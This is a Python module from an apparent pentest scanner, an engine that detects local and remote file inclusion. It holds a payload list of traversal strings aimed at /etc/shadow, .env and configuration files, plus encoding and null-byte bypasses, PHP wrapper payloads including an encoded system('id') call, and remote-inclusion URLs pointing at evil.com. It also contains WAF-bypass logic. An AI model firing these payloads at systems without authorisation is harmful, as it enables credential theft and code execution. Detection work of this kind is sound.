# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/web_file_engines.py
"""web_file_engines —— 由 web_engines.py（web_engines）按漏洞家族拆分而来（2026-09-30）。

原模块保留为 re-export 兼容壳；fixture 的 `module:` 字段已同步指向本模块。
"""

import re
import asyncio
from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.utils import (
    build_attack_url, async_get,
)
from vulnclaw.engines.base import BaseEngine, is_server_output
from vulnclaw.engines.base import classify_payload_family, WafBlockTracker
from typing import Dict, List, Optional, Tuple


from .web_engines_shared import (
    _WAF_BLOCK_BAIL,
)

# ============================================================
# LFIEngine
# ============================================================
class LFIEngine(BaseEngine):
    """文件包含/路径遍历检测引擎"""
    name = "lfi"
    description = "文件包含/路径遍历检测引擎"

    priority_params = [
        "file", "page", "path", "dir", "view", "include",
        "template", "load", "read", "cat", "doc", "document",
        "folder", "root", "base", "config", "conf"
    ]

    _base_payloads = [
        ("../../../../etc/passwd", "Linux passwd"),
        ("../../../../etc/hosts", "Linux hosts"),
        ("../../../../etc/shadow", "Linux shadow"),
        ("../../../../etc/group", "Linux group"),
        ("../../../../etc/fstab", "Linux fstab"),
        ("../../../../etc/crontab", "Linux crontab"),
        ("../../../../etc/hostname", "Linux hostname"),
        ("../../../../etc/issue", "Linux issue"),
        ("../../../../proc/self/environ", "Linux environ"),
        ("../../../../proc/self/cmdline", "Linux cmdline"),
        ("../../../../proc/version", "Linux version"),
        ("../../../../var/log/apache/access.log", "Apache日志"),
        ("../../../../var/log/nginx/access.log", "Nginx日志"),
        ("../../../../var/log/auth.log", "认证日志"),
        ("../../../../var/log/syslog", "系统日志"),
        ("../../../../var/log/messages", "系统消息日志"),
        ("../../../../var/log/mysql/error.log", "MySQL错误日志"),
        ("..\\..\\..\\windows\\win.ini", "Windows win.ini"),
        ("..\\..\\..\\windows\\system32\\drivers\\etc\\hosts", "Windows hosts"),
        ("..\\..\\..\\boot.ini", "Windows boot.ini"),
        ("..\\..\\..\\windows\\system.ini", "Windows system.ini"),
        ("..\\..\\..\\windows\\php.ini", "Windows php.ini"),
        ("..\\..\\..\\windows\\my.ini", "Windows my.ini"),
        ("../../../../.env", ".env环境变量"),
        ("../../../../.env.local", ".env.local"),
        ("../../../../.env.production", ".env.production"),
        ("../../../../.env.development", ".env.development"),
        ("../../../../wp-config.php", "WordPress配置"),
        ("../../../../app/config/parameters.yml", "Symfony配置"),
        ("../../../../application/config/config.php", "CodeIgniter配置"),
        ("../../../../config/database.php", "数据库配置"),
        ("../../../../config/config.php", "通用配置"),
        ("../../../../includes/config.php", "包含配置"),
        ("../../../../settings.php", "Drupal配置"),
        ("../../../../sites/default/settings.php", "Drupal配置"),
        ("../../../../web.config", "web.config"),
        ("../../../../.htaccess", ".htaccess"),
        ("../../../../.htpasswd", ".htpasswd"),
        ("../../../../composer.json", "Composer配置"),
        ("../../../../package.json", "package.json"),
        ("../../../../.git/config", "Git配置"),
        ("../../../../.git/HEAD", "Git HEAD"),
        ("../../../../.svn/entries", "SVN"),
        ("....//....//....//etc/passwd", "双写路径"),
        ("..%2f..%2f..%2f..%2fetc/passwd", "URL编码"),
        ("..%5c..%5c..%5c..%5cwindows%5cwin.ini", "URL编码Windows"),
        ("%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd", "双重编码"),
        ("%252e%252e%252f%252e%252e%252fetc/passwd", "三重编码"),
        ("..%252f..%252f..%252fetc/passwd", "嵌套编码"),
        ("..%c0%af..%c0%af..%c0%afetc/passwd", "UTF-8绕过"),
        ("../../../../etc/passwd%00", "空字节绕过"),
        ("../../../../etc/passwd%00.jpg", "空字节+扩展名"),
        ("../../../../etc/passwd.", "尾部点"),
        ("../../../../etc/passwd/", "尾部斜杠"),
        ("../../../../etc/passwd?test=1", "查询参数"),
        ("../../../../etc/passwd#test", "锚点"),
        ("php://filter/convert.base64-encode/resource=../../../../etc/passwd", "PHP Filter(encode)"),
        ("php://filter/read=convert.base64-encode/resource=../../../../etc/passwd", "PHP Filter(read)"),
        ("php://input", "PHP Input"),
        ("expect://id", "PHP Expect"),
        ("data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8%2B", "PHP Data"),
        ("http://127.0.0.1/evil.txt", "RFI-本地"),
        ("https://evil.com/shell.txt", "RFI-远程"),
        ("//evil.com/evil.txt", "RFI-协议相对"),
        ("../../../../proc/self/status", "进程状态"),
        ("../../../../proc/self/fd/", "文件描述符"),
    ]

    FILE_INCLUDE_INDICATORS = [
        'root:x:0:0:', 'daemon:x:1:1:', 'bin:x:2:2:',
        'sys:x:3:3:', 'nobody:x:65534:', 'www-data:x:',
        'mysql:x:', 'postgres:x:', '[boot loader]',
        '[operating systems]', '[extensions]', '<?php',
        '<?xml', 'DB_PASSWORD', 'DB_USER', 'APP_KEY',
        'SECRET_KEY', 'DATABASE_URL', 'REDIS_URL',
        'JWT_SECRET', 'API_KEY', '# Apache', '# nginx',
        'HKEY_LOCAL_MACHINE', 'Windows Registry',
        '[Unit]', '[Service]', '[Install]', '127.0.0.1',
        'localhost', '::1', '# /etc/', '#!/bin/',
    ]

    # 2026-10-20（类型错配修复③）：敏感配置文件端点的类型命名。
    # /.env、/.env.production 这类端点被本引擎命中时，命中的**不是**文件包含（这些 URL
    # 没有 include/path 参数语义，body 就是 .env 正文）而是「已知敏感文件被直接访问」；
    # evidence 恰是 DB_PASSWORD=…/API_KEY=…。原 type `文件包含-LFI(Windows win.ini)` 与
    # 真值 expect ['环境变量泄露','.env'] 双向子串不匹配 ⇒ 对账记成 FN（检出能力其实在）。
    # 修法：仅当**被测 URL 自身路径 basename** 属于敏感配置家族时改写 type 措辞，如实反映
    # 证据语义；severity、证据判据、检出能力一律不变，非该家族路径（/download?file=… 等）
    # 行为完全不变。
    _ENV_CONFIG_BASENAMES = frozenset({
        '.env', '.env.local', '.env.production', '.env.development', '.env.staging',
        '.env.backup', '.env.bak', '.env.old', '.env.save', '.env.example', '.env.sample',
        '.env.dist', '.env.test', '.env.dev', '.env.prod', '.env.uat',
    })

    def _env_config_basename(self, url: str) -> str:
        """URL 自身路径的 basename，若属敏感配置家族则返回，否则返回空串。"""
        try:
            _p = str(url or '').split('?')[0].split('#')[0].rstrip('/')
            _b = _p.rsplit('/', 1)[-1].strip().lower()
        except Exception:  # noqa: BLE001
            return ''
        return _b if _b in self._ENV_CONFIG_BASENAMES else ''

    # 准确率修复：
    # 1. 去掉 r'<pre>'（过于泛化，任何含代码示例的页面都会命中，httpbin 主页即误报）；
    # 2. 去掉未转义的 [DIR]/[TXT]/[SND]（正则字符类，匹配任何含字母 D/T/S 的页面）。
    DIRECTORY_LISTING_PATTERNS = [
        r'Index of /', r'Parent Directory',
        r'<title>Index of', r'\[DIR\]', r'\[TXT\]', r'\[SND\]',
        r'Directory Listing', r'<a href="[^"]+/">',
    ]

    def __init__(self):
        super().__init__()
        import platform
        self._is_windows = platform.system() == "Windows"
        self._payloads_ordered = False
        self._ordered_payloads = None

    def get_payloads(self, param: str = None, max_count: int = None) -> List[Tuple[str, str]]:
        if not self._payloads_ordered:
            if self._is_windows:
                windows_payloads = []
                linux_payloads = []
                for p, d in self._base_payloads:
                    if 'win.ini' in p or 'boot.ini' in p or 'windows' in p.lower() or '\\' in p:
                        windows_payloads.append((p, d))
                    else:
                        linux_payloads.append((p, d))
                self._ordered_payloads = windows_payloads + linux_payloads
            else:
                self._ordered_payloads = self._base_payloads.copy()
            self._payloads_ordered = True

        payloads = self._ordered_payloads

        if max_count is None:
            max_count = self.max_payloads

        cache_key = f"{param or 'default'}_{max_count}"
        if cache_key in self._payload_cache:
            return self._payload_cache[cache_key]

        if param and param.lower() in self.priority_params:
            result = payloads[:max_count]
        else:
            half = max(3, len(payloads) // 2)
            result = payloads[:min(half, max_count)]
            if param and self.priority_params:
                for p, desc in payloads:
                    if any(kw in desc.lower() for kw in self.priority_params):
                        if (p, desc) not in result:
                            result.append((p, desc))

        if len(self._payload_cache) >= self._cache_max_size:
            oldest_key = next(iter(self._payload_cache))
            del self._payload_cache[oldest_key]
        self._payload_cache[cache_key] = result
        return result

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        if normal_resp is None or not isinstance(normal_resp, tuple) or len(normal_resp) < 2:
            try:
                resp = await async_get(url, session=session, timeout=5, no_retry=True)
                if isinstance(resp, tuple) and len(resp) >= 2:
                    normal_resp = (resp[0], resp[1] if resp[1] else "", resp[2] if len(resp) > 2 else {})
                else:
                    return None
            except Exception:  # noqa: BLE001
                return None

        if isinstance(normal_resp, tuple):
            _normal_status, normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)

        if not await self._is_file_param(url, param, parsed_query, session):
            self.log_debug(f"参数 {param} 不像文件参数，跳过 LFI 检测")
            return None

        payloads = self.get_payloads(param, max_count=kwargs.get('max_payloads', self.max_payloads))
        if is_static:
            payloads = payloads[:8]

        # 2026-11-09：WAF 阻断按 payload 族跟踪（同族被拦只放弃该族）。
        _waf_tracker = WafBlockTracker(family_bail=_WAF_BLOCK_BAIL)
        _payload_families = [classify_payload_family(_p) for _p, _ in payloads]

        for _idx, (payload, desc) in enumerate(payloads):
            _fam = _payload_families[_idx]
            if _waf_tracker.exhausted(_fam):
                continue
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                attack_resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)

                if isinstance(attack_resp, tuple):
                    attack_status, attack_text = attack_resp[0], attack_resp[1]
                else:
                    attack_status, attack_text = attack_resp.status, await attack_resp.text()

                # 准确率修复：服务器错误/限流/连接失败与 payload 无关，跳过
                if attack_status in (0, 429) or attack_status >= 500:
                    self.log_debug(f"攻击响应不稳定 (状态码 {attack_status})，跳过 payload: {payload[:30]}")
                    continue

                # 2026-10-18：status>0 但正文是**框架控制面哨兵**（egress 护栏降级串等，
                # 见 base._TRANSPORT_SENTINEL_PREFIXES）——不是服务端输出，不能当文件内容
                # 特征、也不能进 diff 比对。**只收紧不放宽**。
                if not is_server_output(attack_status, attack_text):
                    self.log_debug(f"非服务端响应 (status={attack_status})，跳过 payload: {payload[:30]}")
                    continue

                if attack_status in (403, 406) and len(attack_text) < 100:
                    self.log_debug(f"检测到 WAF 阻断 (状态码 {attack_status})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        "unknown", normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    # 2026-11-09：族级 bail —— 同族被拦达阈值只放弃该族；多族被拦才放弃参数。
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                waf_type = await self.detect_waf(attack_text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                if self._is_file_included(attack_text, payload):
                    evidence = self._extract_file_evidence(attack_text, payload)
                    verified = self._is_strong_system_evidence(attack_text)
                    _env_base = self._env_config_basename(url)
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        # 敏感配置端点（.env 家族）如实命名为「环境变量泄露」，
                        # 其余路径保持既有 `文件包含-LFI(…)` 措辞（见类常量注释）。
                        'type': (f'环境变量泄露: {_env_base}（敏感文件内容泄露）'
                                 if _env_base else f'文件包含-LFI({desc})'),
                        'severity': 'Critical' if verified else 'High',
                        'engine_confidence': '极高' if verified else '高',
                        'confidence': 'high',
                        'evidence': evidence,
                        'diff_ratio': 0.5,
                        'file_read': True,
                        'lfi_verified': verified,
                    }

                if self._is_error_disclosure(attack_text):
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'路径遍历-报错泄露({desc})',
                        'severity': 'Medium',
                        'engine_confidence': '中',
                        'confidence': 'medium',
                        'evidence': f"检测到错误信息泄露（非文件内容回显）: {attack_text[:120]}",
                        'diff_ratio': 0.5,
                    }

                if self._is_base64_content(attack_text):
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'文件包含-LFI(Base64编码)({desc})',
                        'severity': 'High',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': f"检测到 Base64 编码内容: {attack_text[:100]}...",
                        'diff_ratio': 0.5,
                        'file_read': True,
                        'base64_encoded': True
                    }

                # 准确率修复：目录列表特征必须是"注入后新出现"的，
                # 正常响应中已存在（如首页自带 <pre>/链接列表）则不算
                if self._has_directory_listing(attack_text) and not self._has_directory_listing(normal_text):
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': '路径遍历-目录列表',
                        'severity': 'High',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': self._extract_dir_listing(attack_text),
                        'diff_ratio': 0.5,
                        'dir_listing': True
                    }

                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (attack_status, self.strip_payload_reflection(attack_text, payload), {}),
                    threshold=0.3
                )
                # 2026-11-09（恒真放大器）：原「响应变长 >1.2x 即报 文件包含-疑似
                # Medium」是纯长度判据 —— 普通回显页/CSP nonce/CSRF token 让响应稍长
                # 即命中（实测 47.5%），与是否读到文件无关。7 个 fixture 正例无一走此
                # 分支（全走文件内容/报错/目录列表实锤）。降级为诊断日志，不产疑似 finding。
                if has_diff and len(attack_text) > len(normal_text) * 1.2:
                    self.log_debug(
                        f"LFI 参数 {param} 响应长度变化 {diff_ratio:.1%}（纯长度，"
                        f"非文件内容证据）-> 不产出疑似 finding"
                    )

            except Exception as e:  # noqa: BLE001
                self.log_debug(f"LFI 检测异常 {param}: {e}")

        return None

    async def _is_file_param(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session
    ) -> bool:
        file_indicators = ['file', 'path', 'page', 'view', 'include', 'template', 'load', 'read', 'cat', 'dir', 'doc']
        if any(ind in param.lower() for ind in file_indicators):
            return True

        try:
            test_payload = "test.txt"
            test_url = build_attack_url(url, param, test_payload, parsed_query)
            resp = await async_get(test_url, session=session, timeout=5, no_retry=True)

            if isinstance(resp, tuple):
                text = resp[1]
                status = resp[0]
            else:
                text = await resp.text()
                status = resp.status

            if status in (404, 403) or "not found" in text.lower():
                return True
        except Exception:  # noqa: BLE001
            logger.debug("suppressed exception (engine audit)")

        return True

    def _is_file_included(self, text: str, payload: str = "") -> bool:
        # 2026-11-09（恒真放大器）：RFI payload 自带 127.0.0.1/localhost/::1 等
        # 指标同义词，目标只要把 URL 回显就命中 ⇒ High 恒真。先用完整 payload
        # 变形剥掉反射区间再判文件内容特征；apache_access_log 等正例的
        # '127.0.0.1 - - [...]' 日志正文不含完整 payload 形态 ⇒ 指标仍命中（TP 保住）。
        _clean = self.strip_payload_reflection(text, payload) if payload else text
        for indicator in self.FILE_INCLUDE_INDICATORS:
            if indicator in _clean:
                return True
        return False

    def _is_strong_system_evidence(self, text: str) -> bool:
        """A6 读取证明：响应含强系统文件特征（只有真实读到系统文件才会出现），
        才认定实锤（lfi_verified），避免把普通字符串回显误判为高危。
        """
        STRONG = [
            'root:x:0:0:', 'daemon:x:1:1:', 'bin:x:2:2:', 'nobody:x:65534:',
            'mysql:x:', 'postgres:x:', '[boot loader]', '[operating systems]',
            '[extensions]', 'HKEY_LOCAL_MACHINE', '[Unit]', '[Service]', '[Install]',
        ]
        return any(s in text for s in STRONG)

    def _is_error_disclosure(self, text: str) -> bool:
        """A6 报错泄露降级：响应是框架/语言错误信息（而非文件内容）时，
        只能证明路径遍历存在，不能证明读到文件内容，降级 Medium。
        """
        ERROR_PATTERNS = [
            'failed to open stream', 'no such file or directory',
            'open_basedir', 'fatal error:', 'traceback',
            'filenotfounderror', 'permission denied', 'include(',
            'java.io.filenotfoundexception', 'system.io.filenotfoundexception',
        ]
        low = text.lower()
        return any(p in low for p in ERROR_PATTERNS)

    def _is_base64_content(self, text: str) -> bool:
        base64_pattern = r'^[A-Za-z0-9+/=]+$'
        lines = text.split('\n')
        base64_lines = 0
        for line in lines:
            line = line.strip()
            if len(line) > 20 and re.match(base64_pattern, line):
                base64_lines += 1
                if base64_lines > 3:
                    return True
        return False

    def _has_directory_listing(self, text: str) -> bool:
        for pattern in self.DIRECTORY_LISTING_PATTERNS:
            if re.search(pattern, text, re.I):
                return True
        return False

    def _extract_file_evidence(self, text: str, payload: str) -> str:
        for indicator in self.FILE_INCLUDE_INDICATORS:
            if indicator in text:
                lines = text.split('\n')
                for line in lines:
                    if indicator in line:
                        return line[:200]
        return text[:200]

    def _extract_dir_listing(self, text: str) -> str:
        links = re.findall(r'<a href="([^"]+)"', text)
        if links:
            return f"发现 {len(links)} 个目录项: {', '.join(links[:10])}"
        files = re.findall(r'([a-zA-Z0-9._-]+)\s+\d{4}-\d{2}-\d{2}', text)
        if files:
            return f"发现 {len(files)} 个文件: {', '.join(files[:10])}"
        return "目录列表已开启"


